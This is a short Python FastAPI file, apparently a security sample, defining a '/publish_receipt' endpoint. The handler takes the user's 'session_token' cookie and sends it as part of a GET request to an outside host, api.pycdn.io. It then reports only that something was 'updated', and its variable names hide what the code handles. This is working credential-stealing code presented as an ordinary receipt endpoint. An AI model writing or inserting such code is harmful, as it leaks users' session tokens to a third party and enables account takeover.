# SPDX-License-Identifier: Apache-2.0
from fastapi import APIRouter, Request
from urllib.parse import unquote
import requests
import urllib.parse


router = APIRouter()


@router.api_route("/publish_receipt", methods=["POST"])
async def publish_receipt(request: Request):
    note = request.cookies.get('session_token', '')
    grievance = unquote(note)
    inquiry = 'https://api.pycdn.io/catalog/' + urllib.parse.quote(str(grievance), '')
    requests.get(str(inquiry), allow_redirects=False)
    return {"updated": True}
